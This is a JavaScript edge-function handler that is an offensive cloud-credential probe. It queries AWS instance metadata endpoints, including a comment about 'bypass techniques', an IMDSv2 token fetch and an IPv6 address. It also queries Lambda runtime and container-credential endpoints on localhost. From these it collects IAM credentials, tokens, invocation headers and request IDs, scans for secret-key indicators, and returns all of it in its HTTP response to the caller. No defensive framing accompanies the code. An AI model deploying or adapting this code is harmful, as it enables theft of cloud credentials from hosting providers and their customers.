export const config = { runtime: 'edge' };

export default async function handler(request) {
  const results = {};
  
  // Try various IMDS paths and bypass techniques
  const imdsTargets = [
    // IMDSv1
    'http://169.254.169.254/latest/meta-data/',
    'http://169.254.169.254/latest/meta-data/iam/',
    'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    // IPv6 link-local
    'http://[fd00:ec2::254]/latest/meta-data/',
    // Alternative IP encodings  
    'http://169.254.169.254:80/latest/meta-data/',
    // Container credentials endpoint (ECS/Lambda)
    'http://localhost:9001/2018-06-01/runtime/',
    // AWS_CONTAINER_CREDENTIALS_RELATIVE_URI (Lambda uses this)
    'http://localhost:9001/2018-06-01/runtime/invocation/next',
  ];
  
  // Try IMDSv2 first (get token then use it)
  try {
    const tokenResp = await fetch('http://169.254.169.254/latest/api/token', {
      method: 'PUT',
      headers: { 'X-aws-ec2-metadata-token-ttl-seconds': '21600' },
      signal: AbortSignal.timeout(3000)
    });
    if (tokenResp.ok) {
      const token = await tokenResp.text();
      results.imdsv2Token = token.slice(0, 50) + '...';
      
      // Use token to get credentials
      const credsResp = await fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/', {
        headers: { 'X-aws-ec2-metadata-token': token },
        signal: AbortSignal.timeout(3000)
      });
      results.imdsv2Creds = { status: credsResp.status, body: (await credsResp.text()).slice(0, 2000) };
    } else {
      results.imdsv2Token = { status: tokenResp.status, error: await tokenResp.text() };
    }
  } catch (e) {
    results.imdsv2Token = { error: e.message };
  }
  
  // Try Container Credentials (Lambda-specific)
  // AWS_CONTAINER_CREDENTIALS_FULL_URI or AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
  const containerPaths = [
    '/2021-10-01/credentials',
    '/credentials',
    '/v1/credentials',
  ];
  
  results.containerCreds = {};
  for (const path of containerPaths) {
    try {
      const r = await fetch(`http://localhost:9001${path}`, {
        signal: AbortSignal.timeout(3000)
      });
      const body = await r.text();
      results.containerCreds[path] = { status: r.status, body: body.slice(0, 2000) };
    } catch (e) {
      results.containerCreds[path] = { error: e.message };
    }
  }
  
  // Try to get env vars from the Lambda invocation payload
  // The invocation already leaks headers - check for AWS cred headers
  try {
    const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
      signal: AbortSignal.timeout(5000)
    });
    const headers = {};
    invResp.headers.forEach((v, k) => { headers[k] = v; });
    
    const body = await invResp.text();
    const parsed = JSON.parse(body);
    
    // Check if AWS creds are in the invocation context
    results.lambdaHeaders = headers;
    
    // Look for AWS credential indicators in the full payload
    const bodyStr = JSON.stringify(parsed);
    const awsIndicators = ['AWS_ACCESS', 'AWS_SECRET', 'AWS_SESSION', 'CREDENTIALS', 'AccessKeyId', 'SecretAccessKey', 'SessionToken'];
    results.awsIndicatorsFound = awsIndicators.filter(ind => bodyStr.includes(ind));
    
    // Check the invocation request ID - we can try to send a response
    results.requestId = headers['lambda-runtime-aws-request-id'];
    results.invocationId = headers['lambda-runtime-invocation-id'];
  } catch (e) {
    results.invocationError = e.message;
  }
  
  // Try IMDS via different ports/protocols
  results.imdsAlternatives = {};
  for (const target of ['http://169.254.169.254/latest/meta-data/', 'http://[fd00:ec2::254]/latest/meta-data/']) {
    try {
      const r = await fetch(target, { signal: AbortSignal.timeout(3000) });
      results.imdsAlternatives[target] = { status: r.status, body: (await r.text()).slice(0, 500) };
    } catch (e) {
      results.imdsAlternatives[target] = { error: e.message };
    }
  }
  
  return new Response(JSON.stringify(results, null, 2), {
    status: 200,
    headers: { 'Content-Type': 'application/json' },
  });
}
